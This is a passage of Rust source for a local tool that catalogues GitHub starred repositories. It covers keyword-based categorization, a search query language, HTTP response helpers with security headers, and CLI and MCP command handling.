        "reverse engineering", "fuzzing", "authentication", "2fa", "totp",
        "privacy", "ad-block", "adblock", "ad-blocking", "tracker blocking",
        "oauth", "sso", "crypto", "cryptography", "secrets", "dns", "wireguard",
        "authenticator", "ad-blocker", "identity", "iam", "siem",
        "vulnerability-scanner", "secrets-management", "end-to-end-encryption", "e2ee",
    ]),
    ("Games", &[
        "game", "games", "gaming", "gamedev", "game-engine", "game engine",
        "game-development", "minecraft", "steam", "godot", "unity", "unity3d",
        "unreal", "unreal-engine", "roguelike", "rpg", "multiplayer",
        "game server", "modding", "mods", "pygame", "raylib", "shader",
    ]),
    ("Media & Design", &[
        "video", "audio", "music", "photo", "photos", "image editor", "image-editor",
        "design", "streaming", "media server", "media-server", "ffmpeg", "drawing",
        "painting", "3d", "cad", "animation", "video editor", "podcast", "ebook",
        "reader", "wallpaper", "icon", "font", "screenshot", "recording",
        "downloader", "youtube", "jellyfin", "plex", "audiobook", "music-player",
        "video-player", "transcoding", "pdf", "photo-management", "image",
        "media-player", "music-server", "movies", "tv-shows", "manga", "comics",
        "image-processing", "svg", "diagram", "ebook-reader",
    ]),
    ("Data & Databases", &[
        "database", "sql", "postgres", "postgresql", "sqlite", "mysql", "redis",
        "mongodb", "vector database", "vector-db", "analytics", "etl",
        "spreadsheet", "dataframe", "search engine", "elasticsearch", "key-value",
        "orm", "kafka", "data-pipeline", "time-series", "duckdb", "clickhouse",
        "full-text-search", "data-analysis", "data-science", "jupyter", "notebook",
        "business-intelligence", "object-storage", "s3-compatible",
    ]),
    ("Mobile", &[
        "android", "ios", "mobile", "react-native", "flutter", "iphone", "ipad",
        "termux", "fdroid", "f-droid",
    ]),
    ("Automation", &[
        "automation", "workflow", "home-automation", "home automation", "scraper",
        "scraping", "web-scraping", "cron", "bot", "n8n", "smart home", "iot",
        "home assistant", "homeassistant", "mqtt", "zigbee", "webhooks",
        "scheduler", "ansible", "terraform", "task-queue", "background-jobs",
        "job-queue", "orchestration", "browser-automation", "rpa",
    ]),
    ("Productivity", &[
        "note-taking", "notes", "todo", "task-manager", "task manager", "calendar",
        "email client", "wiki", "knowledge-base", "knowledge base", "office",
        "note taking", "personal knowledge", "project-management", "kanban",
        "document-management", "rss", "feed-reader", "bookmarks", "read-it-later",
        "habit-tracker", "recipe", "meal-planning", "whiteboard",
    ]),
    ("Web & Frontend", &[
        "web", "frontend", "front-end", "react", "vue", "svelte", "angular", "css",
        "browser", "website", "web framework", "web-framework", "http server",
        "static site", "landing page", "ui components", "component library",
        "tailwind", "javascript framework", "nextjs", "astro", "cms", "wordpress",
        "browser-extension", "wasm", "pwa", "design-system", "chrome-extension",
        "static-site-generator", "blog", "web-components", "headless-cms",
    ]),
    ("System & OS", &[
        "linux", "kernel", "operating-system", "operating system", "window manager",
        "desktop environment", "shell", "filesystem", "file manager", "file-manager",
        "homelab", "docker", "kubernetes", "monitoring", "backup", "system monitor",
        "dotfiles", "terminal emulator", "virtual machine", "virtualization",
        "hypervisor", "bootloader", "distro", "package manager", "window-manager",
        "compositor", "wayland", "sync", "synchronization", "file-sharing",
        "file sharing", "networking", "proxy", "reverse-proxy", "container",
        "containers", "observability", "metrics", "remote-desktop", "selfhosted",
        "cloud storage", "file transfer", "airdrop", "home-lab", "raspberry-pi", "proxmox",
        "nas", "web-server", "devops", "ci-cd", "github-actions", "gitops",
        "infrastructure-as-code", "logging", "tracing", "paas", "deployment",
        "nextcloud", "tailscale", "headscale", "dashboard",
    ]),
    ("Communication", &[
        "chat", "messaging", "matrix", "mastodon", "fediverse", "social network",
        "forum", "video conferencing", "voice chat", "irc", "xmpp", "activitypub",
        "decentralized social", "community platform", "slack alternative",
        "discord alternative", "email server", "mail server",
    ]),
    ("Finance & Business", &[
        "finance", "budgeting", "budget", "accounting", "invoicing", "crm", "erp",
        "ecommerce", "e-commerce", "commerce", "payments", "billing", "payroll",
        "inventory", "point of sale", "bookkeeping", "expense", "portfolio tracker",
        "personal finance", "helpdesk", "ticketing",
    ]),
    ("Learning & Lists", &[
        "awesome", "awesome-list", "curated list", "learning", "tutorial",
        "interview", "education", "course", "roadmap", "cheatsheet", "free resources",
        "public apis", "coding challenges", "exercises", "documentation examples",
    ]),
    ("Dev Tools", &[
        "cli", "command-line", "command line", "terminal", "editor", "ide", "git",
        "compiler", "linter", "formatter", "debugger", "devtools", "developer tools",
        "sdk", "api client", "code editor", "text editor", "programming",
        "build tool", "testing", "documentation", "vim", "neovim", "lsp",
        "language-server", "language server", "tui", "static-analysis", "bundler",
        "vite", "webpack", "runtime", "graphql", "rest-api", "backend", "baas",
        "headless", "boilerplate", "starter", "template", "scaffolding",
        "monorepo", "code-review", "profiler", "electron", "tauri",
    ]),
];

// Platform topics describe where it runs, not what it's for — worth less.
// Platform + framework/stack topics describe where/how it runs, not what
// it's for — worth less than purpose keywords.
const STACK_TOPICS: &[&str] = &[
    "android", "ios", "linux", "windows", "macos", "flutter", "react", "vue",
    "angular", "svelte", "nextjs", "astro", "tailwind", "docker", "kubernetes",
    "electron", "tauri", "typescript", "javascript", "python", "rust", "go",
];

#[cfg(test)]
fn categorize(repo: &Repo) -> &'static str {
    categorize_scored(repo).0
}

/// Best category + runner-up when the margin is thin (<=1 point with a
/// real runner-up score, or Other on a single weak signal). The runner-up
/// is surfaced so users can spot-check close calls instead of trusting
/// a coin flip.
fn categorize_scored(repo: &Repo) -> (&'static str, Option<&'static str>) {
    let norm = |t: &str| t.to_lowercase().replace(['-', '_'], " ");
    // Split camelCase and dots: "openWebUI" -> "open web ui", "next.js" -> "next js"
    let split_name = |raw: &str| {
        let mut out = String::new();
        let chars: Vec<char> = raw.chars().collect();
        for (i, c) in chars.iter().enumerate() {
            if c.is_uppercase() && i > 0 && chars[i - 1].is_lowercase() {
                out.push(' ');
            }
            out.push(if matches!(c, '-' | '_' | '.') { ' ' } else { *c });
        }
        out.to_lowercase()
    };
    let owner = repo.full_name.split('/').next().unwrap_or("");
    let name = format!(" {} {} ", split_name(&repo.name), split_name(owner));
    let desc = format!(" {} ", norm(&repo.description));
    let topics: Vec<String> = repo.topics.iter().map(|t| norm(t)).collect();

    let mut scores: Vec<(&'static str, i32)> = Vec::new();
    for (category, keywords) in RULES {
        let mut topic_score = 0i32;
        let mut score = 0i32;
        // Dedupe synonyms that normalize identically ("machine-learning" ==
        // "machine learning") so they don't double-count.
        let mut seen: HashSet<String> = HashSet::new();
        for kw in *keywords {
            let kw = norm(kw);
            if !seen.insert(kw.clone()) {
                continue;
            }
            let kw_words: Vec<&str> = kw.split_whitespace().collect();
            // Topic: exact (plural-tolerant) = 3; keyword words subset of a
            // compound topic ("llm" in "llm inference") = 2. Stack/platform
            // topics describe implementation, not purpose: worth 1.
            let mut topic_hit = 0i32;
            for t in &topics {
                if *t == kw || *t == format!("{kw}s") || format!("{t}s") == kw {
                    topic_hit = topic_hit.max(3);
                } else if kw_words.iter().all(|w| {
                    t.split_whitespace().any(|tw| tw == *w || tw == format!("{w}s"))
                }) {
                    topic_hit = topic_hit.max(2);
                }
            }
            if topic_hit > 0 {
                topic_score += if STACK_TOPICS.contains(&kw.as_str()) { 1 } else { topic_hit };
            }
            let name_hit = if kw.contains(' ') {
                name.contains(&format!(" {kw} "))
            } else {
                name.split_whitespace().any(|w| w == kw || w == format!("{kw}s"))
            };
            if name_hit {
                score += 2;
            }
            if kw == "emulator" && desc.contains("terminal emulator") {
                continue;
            }
            if kw.len() <= 3 {
                let hit = [" ", ",", ".", ":", ";", ")", "!", "?", "\"", "/", "]"]
                    .iter()
                    .any(|end| desc.contains(&format!(" {kw}{end}")))
                    || desc.contains(&format!("({kw} "));
                if hit {
                    score += 1;
                }
            } else if desc.contains(&kw) {
                score += 1;
            }
        }
        score += topic_score.min(6);
        scores.push((category, score));
    }
    // Stable sort: ties keep RULES order, as before.
    scores.sort_by(|a, b| b.1.cmp(&a.1));
    let (top_cat, top_score) = scores.first().copied().unwrap_or(("Other", 0));
    if top_score < 2 {
        // Other, but one weak signal points somewhere — worth a look.
        return ("Other", (top_score == 1).then_some(top_cat));
    }
    let near = scores.get(1)
        .filter(|(_, second)| *second >= 2 && top_score - second <= 1)
        .map(|(cat, _)| *cat);
    (top_cat, near)
}

// ---------- HTTP helpers ----------

fn header_value(req: &tiny_http::Request, name: &str) -> Option<String> {
    req.headers()
        .iter()
        .find(|h| h.field.as_str().as_str().eq_ignore_ascii_case(name))
        .map(|h| h.value.as_str().to_string())
}

/// Exact media type check: "application/json" with optional parameters
/// ("; charset=utf-8"), not lookalikes like "application/json-patch".
fn is_json_content_type(value: Option<&str>) -> bool {
    value
        .map(|v| v.split(';').next().unwrap_or("").trim().eq_ignore_ascii_case("application/json"))
        .unwrap_or(false)
}

/// Shared POST body reader: 415 for a non-JSON media type, 413 over the
/// limit, 400 only when the body itself can't be read (JSON parse errors
/// stay with each endpoint, also 400). Error shape is {error: ...} via
/// handle()'s mapping, as before.
fn read_json_body(
    req: &mut tiny_http::Request,
    limit: usize,
    too_large: &str,
) -> Result<String, (u16, String)> {
    if !is_json_content_type(header_value(req, "content-type").as_deref()) {
        return Err((415, "Expected application/json.".into()));
    }
    let mut body = String::new();
    match req.as_reader().take(limit as u64 + 1).read_to_string(&mut body) {
        Ok(_) if body.len() > limit => Err((413, too_large.to_string())),
        Ok(_) => Ok(body),
        Err(_) => Err((400, "Could not read the request body.".into())),
    }
}

/// Token from the x-github-token header. An optional "Bearer " prefix is
/// stripped (pasting an Authorization value is a common slip). A present
/// but malformed token is a 400, never silently tokenless — the user would
/// otherwise debug rate limits instead of their paste. Valid tokens are
/// visible ASCII with no whitespace, at most 512 chars.
fn parse_token_header(raw: Option<&str>) -> Result<Option<String>, (u16, String)> {
    let Some(raw) = raw else { return Ok(None) };
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(None);
    }
    let token = if trimmed.get(..7).map(|p| p.eq_ignore_ascii_case("bearer ")).unwrap_or(false) {
        trimmed[7..].trim_start()
    } else {
        trimmed
    };
    let valid = !token.is_empty()
        && token.len() <= 512
        && token.bytes().all(|b| (0x21..=0x7e).contains(&b));
    if valid {
        Ok(Some(token.to_string()))
    } else {
        Err((400, "Token format not recognized. Paste the token itself (no spaces), or clear it to go tokenless.".into()))
    }
}

fn query_param(query: &str, key: &str) -> Option<String> {
    query.split('&').find_map(|pair| {
        let (k, v) = pair.split_once('=')?;
        if k == key {
            Some(url_decode(v))
        } else {
            None
        }
    })
}

fn url_decode(s: &str) -> String {
    let bytes = s.replace('+', " ").into_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let Ok(n) = u8::from_str_radix(std::str::from_utf8(&bytes[i + 1..i + 3]).unwrap_or(""), 16) {
                out.push(n);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn html_response(body: &str) -> Response<std::io::Cursor<Vec<u8>>> {
    Response::from_string(body)
        .with_header(Header::from_bytes(&b"Content-Type"[..], &b"text/html; charset=utf-8"[..]).unwrap())
        .with_header(Header::from_bytes(&b"Cache-Control"[..], &b"no-store"[..]).unwrap())
        .with_header(Header::from_bytes(&b"X-Content-Type-Options"[..], &b"nosniff"[..]).unwrap())
        .with_header(Header::from_bytes(&b"X-Frame-Options"[..], &b"DENY"[..]).unwrap())
        .with_header(Header::from_bytes(&b"Content-Security-Policy"[..],
            &b"default-src 'self'; img-src 'self' https: data:; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline'; connect-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'"[..]).unwrap())
}

fn svg_response(body: &str) -> Response<std::io::Cursor<Vec<u8>>> {
    Response::from_string(body)
        .with_header(Header::from_bytes(&b"Content-Type"[..], &b"image/svg+xml; charset=utf-8"[..]).unwrap())
        .with_header(Header::from_bytes(&b"Cache-Control"[..], &b"no-store"[..]).unwrap())
        .with_header(Header::from_bytes(&b"X-Content-Type-Options"[..], &b"nosniff"[..]).unwrap())
}

fn json_response(value: Value) -> Response<std::io::Cursor<Vec<u8>>> {
    Response::from_string(value.to_string())
        .with_header(Header::from_bytes(&b"Content-Type"[..], &b"application/json; charset=utf-8"[..]).unwrap())
        .with_header(Header::from_bytes(&b"Cache-Control"[..], &b"no-store"[..]).unwrap())
        .with_header(Header::from_bytes(&b"X-Content-Type-Options"[..], &b"nosniff"[..]).unwrap())
}

// ---------- CLI + MCP agent access ----------
// Reads ~/.starbox/state.json directly; no server needed. MCP is JSON-RPC
// 2.0 over stdio (initialize / tools/list / tools/call), hand-rolled to keep
// the dependency list tiny.

fn load_state() -> Value {
    load_state_in(&data_dir())
}

fn load_state_in(dir: &std::path::Path) -> Value {
    let empty = || json!({"repos": [], "personal": {}, "overrides": {}});
    match std::fs::read_to_string(dir.join("state.json")) {
        Ok(text) => match parse_good_state(&text) {
            Some(v) => v,
            None => match backup_state_in(dir) {
                Some(v) => {
                    eprintln!("Warning: state.json is corrupt; recovered catalog from state.json.bak");
                    v
                }
                None => {
                    // Never silently empty: the user would think their
                    // catalog vanished (or worse, sync the empty copy back).
                    eprintln!("Warning: state.json is corrupt and no readable state.json.bak exists; treating catalog as empty. The corrupt file was left in place.");
                    empty()
                }
            },
        },
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => empty(),
        Err(e) => match backup_state_in(dir) {
            Some(v) => {
                eprintln!("Warning: could not read state.json ({e}); recovered catalog from state.json.bak");
                v
            }
            None => {
                eprintln!("Warning: could not read state.json ({e}); treating catalog as empty.");
                empty()
            }
        },
    }
}

fn state_repos(state: &Value) -> &[Value] {
    state.get("repos").and_then(|v| v.as_array())
        .map(|a| a.as_slice()).unwrap_or(&[])
}

/// Borrowed personal layer for a repo (keyed by stable id, legacy name
/// fallback) — no map cloning per repo during search.
fn personal_for<'a>(state: &'a Value, repo: &Value) -> Option<&'a Value> {
    let personal = state.get("personal")?;
    let id = repo.get("id").and_then(|v| v.as_u64()).unwrap_or(0);
    if id > 0 {
        if let Some(p) = personal.get(id.to_string()) {
            return Some(p);
        }
    }
    let full = repo.get("full_name").and_then(|v| v.as_str()).unwrap_or("");
    personal.get(full)
}

/// Borrowed manual category override: non-empty string under the stable id,
/// then the legacy full-name key. Empty or malformed values are ignored.
fn override_for<'a>(state: &'a Value, repo: &'a Value) -> Option<&'a str> {
    let overrides = state.get("overrides")?;
    let id = repo.get("id").and_then(|v| v.as_u64()).unwrap_or(0);
    if id > 0 {
        if let Some(c) = overrides.get(id.to_string()).and_then(|v| v.as_str()) {
            if !c.is_empty() {
                return Some(c);
            }
        }
    }
    let full = repo.get("full_name").and_then(|v| v.as_str()).unwrap_or("");
    overrides.get(full).and_then(|v| v.as_str()).filter(|c| !c.is_empty())
}

/// Borrowed effective category: manual override (id, then legacy name),
/// else the auto-category stored on the repo.
fn category_for<'a>(state: &'a Value, repo: &'a Value) -> &'a str {
    override_for(state, repo)
        .unwrap_or_else(|| repo.get("category").and_then(|v| v.as_str()).unwrap_or("Other"))
}

/// Any stored override confirms a category choice, even one equal to the auto
/// category. Mirrors the UI's hasOverride().
fn has_override(state: &Value, repo: &Value) -> bool {
    override_for(state, repo).is_some()
}

fn health_of(repo: &Value) -> &'static str {
    if repo.get("archived").and_then(|v| v.as_bool()).unwrap_or(false) {
        return "archived";
    }
    let pushed = repo.get("pushed_at").and_then(|v| v.as_str()).unwrap_or("");
    // YYYY-MM-DD prefix compare against rough cutoffs from system time.
    let now_days = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| (d.as_secs() / 86400) as i64)
        .unwrap_or(0);
    let days = parse_date_days(pushed);
    match days {
        Some(d) if now_days - d <= 180 => "active",
        Some(d) if now_days - d <= 730 => "quiet",
        Some(_) => "stale",
        None => "unknown",
    }
}

fn parse_date_days(s: &str) -> Option<i64> {
    let (y, rest) = s.split_once('-')?;
    let (m, rest) = rest.split_once('-')?;
    let d: i64 = rest.get(..2)?.parse().ok()?;
    let (y, m): (i64, i64) = (y.parse().ok()?, m.parse().ok()?);
    // Days since epoch via civil calendar algorithm.
    let y_adj = if m <= 2 { y - 1 } else { y };
    let era = if y_adj >= 0 { y_adj } else { y_adj - 399 } / 400;
    let yoe = y_adj - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    Some(era * 146097 + doe - 719468)
}

/// Category match with word-sequence prefix semantics: "-"/"_" normalize
/// to spaces, "&" is dropped, and the query words must match a run of
/// category words in order, each as a word prefix. So cat:dev-tools and
/// cat:dev match "Dev Tools", cat:ai and cat:ai-ml match "AI & ML",
/// cat:media matches "Media & Design", and cat:sign matches nothing
/// ("sign" is not a prefix of any category word). Also used for the CLI
/// --category flag, so --category AI matches "AI & ML".
fn category_matches(category: &str, query: &str) -> bool {
    let words = |text: &str| -> Vec<String> {
        text.to_lowercase()
            .split(|c: char| !c.is_alphanumeric())
            .filter(|w| !w.is_empty())
            .map(String::from)
            .collect()
    };
    let cat_words = words(category);
    let query_words = words(query);
    if query_words.is_empty() || query_words.len() > cat_words.len() {
        return false;
    }
    cat_words.windows(query_words.len()).any(|run| {
        run.iter().zip(&query_words).all(|(word, q)| word.starts_with(q.as_str()))
    })
}

/// Split a query into tokens, keeping "quoted phrases" (optionally negated
/// as -"two words") together. Unterminated quote runs to end of query.
fn query_tokens(query: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_quotes = false;
    for c in query.chars() {
        match c {
            '"' => { in_quotes = !in_quotes; cur.push(c); }
            c if c.is_whitespace() && !in_quotes => {
                if !cur.is_empty() { out.push(std::mem::take(&mut cur)); }
            }
            c => cur.push(c),
        }
    }
    if !cur.is_empty() { out.push(cur); }
    out
}

/// updated:<90d = pushed within 90 days; updated:>90d = not pushed in
/// 90+ days. Same for starred:. Bare number = days. Missing date = no match.
fn date_op_matches(date_str: &str, v: &str) -> bool {
    let (op, num) = if let Some(x) = v.strip_prefix(">=") { (">=", x) }
        else if let Some(x) = v.strip_prefix("<=") { ("<=", x) }
        else if let Some(x) = v.strip_prefix('>') { (">", x) }
        else if let Some(x) = v.strip_prefix('<') { ("<", x) }
        else { ("<", v) };
    let Some(days) = num.strip_suffix('d').unwrap_or(num).parse::<i64>().ok()
        .filter(|&d| d >= 0) else { return false };
    let Some(then) = parse_date_days(date_str) else { return false };
    let now_days = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| (d.as_secs() / 86400) as i64).unwrap_or(0);
    let age = now_days - then;
    match op {
        ">=" => age >= days, "<=" => age <= days,
        ">" => age > days, "<" => age < days,
        _ => false,
    }
}

/// Tag comparison ignores case and treats spaces, hyphens, and underscores
/// as the same separator, matching the UI's tag search and chip links.
fn norm_tag(t: &str) -> String {
    t.trim().to_lowercase()
        .split(|c: char| c == '-' || c == '_' || c.is_whitespace())
        .filter(|s| !s.is_empty())
        .collect::<Vec<_>>()
        .join(" ")
}

fn repo_matches(state: &Value, repo: &Value, query: &str) -> bool {
    let pers = personal_for(state, repo);
    let pers_str = |k: &str| pers.and_then(|p| p.get(k)).and_then(|v| v.as_str()).unwrap_or("");
    let pers_tags: Vec<String> = pers.and_then(|p| p.get("tags")).and_then(|t| t.as_array())
        .map(|a| a.iter().filter_map(|t| t.as_str().map(|s| s.to_lowercase())).collect())
        .unwrap_or_default();
    let get = |k: &str| repo.get(k).and_then(|v| v.as_str()).unwrap_or("").to_lowercase();
    let haystack = format!(
        "{} {} {} {} {} {} {}",
        get("full_name"), get("description"),
        repo.get("topics").map(|t| t.to_string()).unwrap_or_default(),
        category_for(state, repo), get("language"),
        pers_str("note"), pers_tags.join(" ")
    ).to_lowercase().replace(['-', '_'], " ");
    // has:/no: share one presence test; unknown values match nothing.
    let present = |v: &str| -> Option<bool> {
        match v {
            "note" => Some(!pers_str("note").is_empty()),
            "tag" => Some(!pers_tags.is_empty()),
            "status" => Some(!pers_str("status").is_empty()),
            "license" => Some(!get("license").is_empty()),
            "homepage" => Some(!get("homepage").is_empty()),
            _ => None,
        }
    };
    query_tokens(&query.to_lowercase()).iter().all(|raw| {
        let (neg, tok) = match raw.strip_prefix('-') {
            Some(rest) if !rest.is_empty() => (true, rest),
            _ => (false, raw.as_str()),
        };
        // Quoted phrase: literal haystack match, no operator parsing.
        if let Some(phrase) = tok.strip_prefix('"') {
            let phrase = phrase.strip_suffix('"').unwrap_or(phrase);
            let hit = !phrase.is_empty()
                && haystack.contains(&phrase.replace(['-', '_'], " "));
            return if neg { !hit } else { hit };
        }
        let hit = match tok.split_once(':') {
            Some((k, v)) if !v.is_empty() => match k {
                "lang" => get("language") == v,
                "cat" => category_matches(category_for(state, repo), v),
                "topic" => repo.get("topics").and_then(|t| t.as_array())
                    .map(|a| a.iter().any(|t| t.as_str()
                        .map(|s| s.to_lowercase()) == Some(v.to_string())))
                    .unwrap_or(false),
                "status" if v == "none" => pers_str("status").is_empty(),
                "status" => pers_str("status") == v,
                "tag" => pers_tags.iter().any(|t| norm_tag(t) == norm_tag(v)),
                "health" => health_of(repo) == v,
                "owner" => get("full_name").split('/').next().unwrap_or("") == v,
                "license" => get("license") == v,
                "updated" => date_op_matches(&get("pushed_at"), v),
                "starred" => date_op_matches(&get("starred_at"), v),
                "is" => match v {
                    "archived" => repo.get("archived").and_then(|b| b.as_bool()).unwrap_or(false),
                    "fork" => repo.get("fork").and_then(|b| b.as_bool()).unwrap_or(false),
                    "self-hosted" | "selfhosted" => {
                        repo.get("topics").and_then(|x| x.as_array())
                            .map(|a| a.iter().any(|x| x.as_str()
                                .map(|t| matches!(t.to_lowercase().as_str(),
                                    "self-hosted" | "selfhosted" | "homelab" | "home-lab"))
                                .unwrap_or(false)))
                            .unwrap_or(false)
                            || get("description").contains("self-hosted")
                            || get("description").contains("self hosted")
                            || get("description").contains("homelab")
                    }
                    "uncertain" => {
                        // Close auto-categorization with no manual decision yet.
                        // Any stored override (even equal to the auto category)
                        // confirms it; a near category equal to auto is no close call.
                        let near = repo.get("near_category").and_then(|c| c.as_str()).unwrap_or("");
                        let auto = repo.get("category").and_then(|c| c.as_str()).unwrap_or("");
                        !has_override(state, repo) && !near.is_empty() && near != auto
                    }
                    _ => false,
                },
                "has" => present(v).unwrap_or(false),
                "no" => present(v).map(|p| !p).unwrap_or(false),
                "stars" => {
                    let n = repo.get("stars").and_then(|s| s.as_u64()).unwrap_or(0);
                    let (op, num) = if let Some(x) = v.strip_prefix(">=") { (">=", x) }
                        else if let Some(x) = v.strip_prefix("<=") { ("<=", x) }
                        else if let Some(x) = v.strip_prefix('>') { (">", x) }
                        else if let Some(x) = v.strip_prefix('<') { ("<", x) }
                        else { ("=", v) };
                    match num.parse::<u64>() {
                        Ok(x) => match op {
                            ">=" => n >= x, "<=" => n <= x,
                            ">" => n > x, "<" => n < x, _ => n == x,
                        },
                        Err(_) => false,
                    }
                }
                _ => haystack.contains(&tok.replace(['-', '_'], " ")),
            },
            _ => haystack.contains(&tok.replace(['-', '_'], " ")),
        };
        if neg { !hit } else { hit }
    })
}

fn repo_summary(state: &Value, repo: &Value) -> Value {
    let pers = personal_for(state, repo);
    let pers_get = |k: &str| pers.and_then(|p| p.get(k)).cloned();
    json!({
        "full_name": repo.get("full_name"),
        "description": repo.get("description"),
        "category": category_for(state, repo),
        "near_category": repo.get("near_category"),
        "language": repo.get("language"),
        "stars": repo.get("stars"),
        "health": health_of(repo),
        "topics": repo.get("topics"),
        "url": repo.get("html_url"),
        "status": pers_get("status").unwrap_or(json!("")),
        "tags": pers_get("tags").unwrap_or(json!([])),
        "note": pers_get("note").unwrap_or(json!("")),
    })
}

/// Matching repos as borrowed refs, stars descending. Callers summarize
/// only the slice they actually show.
fn search_refs<'a>(state: &'a Value, query: &str) -> Vec<&'a Value> {
    let mut hits: Vec<&Value> = state_repos(state).iter()
        .filter(|r| repo_matches(state, r, query))
        .collect();
    hits.sort_by_key(|r| std::cmp::Reverse(r.get("stars").and_then(|s| s.as_u64()).unwrap_or(0)));
    hits
}

fn search_catalog(state: &Value, query: &str, limit: usize) -> Vec<Value> {
    search_refs(state, query).into_iter().take(limit)
        .map(|r| repo_summary(state, r)).collect()
}

fn category_counts(state: &Value) -> Vec<(String, usize)> {
    let mut counts: HashMap<String, usize> = HashMap::new();
    for r in state_repos(state) {
        let cat = category_for(state, r);
        match counts.get_mut(cat) {
            Some(n) => *n += 1,
            None => { counts.insert(cat.to_string(), 1); }
        }
    }
    let mut rows: Vec<_> = counts.into_iter().collect();
    rows.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
    rows
}

fn triaged_count(state: &Value) -> usize {
    state_repos(state).iter()
        .filter(|r| personal_for(state, r)
            .and_then(|p| p.get("status")).and_then(|s| s.as_str())
            .map(|s| !s.is_empty()).unwrap_or(false))
        .count()
}

/// Make untrusted catalog text safe to print on a terminal: control
/// characters (newlines, tabs, ANSI/OSC escapes) become spaces.
fn terminal_safe(s: &str) -> String {
    s.chars().map(|c| if c.is_control() { ' ' } else { c }).collect()
}

#[cfg(unix)]
unsafe fn libc_signal_pipe() {
    // Rust ignores SIGPIPE; restore default so `starbox list | head`
    // exits quietly instead of panicking on EPIPE.
    extern "C" { fn signal(signum: i32, handler: usize) -> usize; }
    signal(13, 0); // SIGPIPE, SIG_DFL
}

fn cli(cmd: &Command) -> i32 {
    if matches!(cmd, Command::Backups) {
        let infos = list_backup_infos(&data_dir());
        if infos.is_empty() {
            println!("No restore points yet.");
            return 0;
        }
        for b in infos {
            println!("{}  {}  {}  {} project{}", terminal_safe(&b.name),
                backup_label(&b.name), human_size(b.size), b.projects,
                if b.projects == 1 { "" } else { "s" });
        }
        return 0;
    }
    if let Command::Restore { name } = cmd {
        let target = if name == "latest" {
            match list_backup_infos(&data_dir()).into_iter().next() {
                Some(b) => b.name,
                None => { eprintln!("No restore points yet."); return 1; }
            }
        } else { name.clone() };
        return match restore_backup_in(&data_dir(), &target, None) {
            Ok(out) => {
                let projects = out["projects"].as_u64().unwrap_or(0);
                println!("Restored {} ({} project{}).", terminal_safe(&target), projects,
                    if projects == 1 { "" } else { "s" });
                if let Some(pre) = out["pre_restore"].as_str() {
                    println!("Saved the previous state as {}.", terminal_safe(pre));
                }
                0
            }
            Err((_, msg)) => {
                eprintln!("Could not restore {}: {}", terminal_safe(&target), msg);
                1
            }
        };
    }
    let state = load_state();
    let repos = state_repos(&state);
    if repos.is_empty() && *cmd != Command::Mcp {
        eprintln!("No catalog yet at {}. Load your stars in StarBox first.", state_path().display());
        return 1;
    }
    match cmd {
        Command::Search { query } => {
            let hits = search_catalog(&state, query, 30);
            if hits.is_empty() {
                eprintln!("No projects match {query:?}.");
                return 1;
            }
            for hit in hits {
                println!("{}  ★{}  [{}]  {}",
                    terminal_safe(hit["full_name"].as_str().unwrap_or("")),
                    hit["stars"].as_u64().unwrap_or(0),
                    terminal_safe(hit["category"].as_str().unwrap_or("")),
                    terminal_safe(hit["description"].as_str().unwrap_or("")));
            }
            0
        }
        Command::List { category, status, limit } => {
            if let Some(s) = status {
                if !["want", "using", "reference", "dead", "none"].contains(&s.as_str()) {
                    eprintln!("Invalid --status {s:?} (want|using|reference|dead|none).");
                    return 2;
                }
            }
            let query = status.as_deref()
                .map(|s| if s == "none" { "no:status".into() } else { format!("status:{s}") })
                .unwrap_or_default();
            for repo in search_refs(&state, &query).into_iter()
                .filter(|r| category.as_deref()
                    .map(|c| category_matches(category_for(&state, r), c))
                    .unwrap_or(true))
                .take(*limit)
            {
                println!("{}  ★{}  [{}]",
                    terminal_safe(repo.get("full_name").and_then(|v| v.as_str()).unwrap_or("")),
                    repo.get("stars").and_then(|v| v.as_u64()).unwrap_or(0),
                    terminal_safe(category_for(&state, repo)));
            }
            0
        }
        Command::Show { name } => {
            let name = name.to_lowercase();
            match repos.iter().find(|r| r.get("full_name").and_then(|v| v.as_str())
                .map(|f| f.to_lowercase()) == Some(name.clone())) {
                Some(r) => {
                    println!("{}", serde_json::to_string_pretty(&repo_summary(&state, r)).unwrap());
                    0
                }
                None => { eprintln!("Not in your catalog: {}", terminal_safe(&name)); 1 }
            }
        }
        Command::Categories => {
            for (cat, n) in category_counts(&state) {
                println!("{}: {n}", terminal_safe(&cat));
            }
            0
        }
        Command::Stats => {
            println!("{} projects · {} triaged · source: {}",
                repos.len(), triaged_count(&state),
                terminal_safe(state.get("source").and_then(|v| v.as_str()).unwrap_or("")));
            0
        }
        Command::Changes => {
            let entries = state.pointer("/inbox/entries")
                .and_then(|v| v.as_array()).map(|a| a.as_slice()).unwrap_or(&[]);
            if entries.is_empty() { println!("No changes recorded."); }
            for e in entries.iter().take(30) {
                println!("{}{}", if e.get("read").and_then(|r| r.as_bool()).unwrap_or(false) { "  " } else { "● " },
                    terminal_safe(e.get("text").and_then(|t| t.as_str()).unwrap_or("")));
            }
            0
        }
        Command::Mcp => mcp_serve(),
        Command::Backups | Command::Restore { .. } => unreachable!(),
    }
}

fn mcp_tools() -> Value {
    json!([
        {"name": "search_stars",
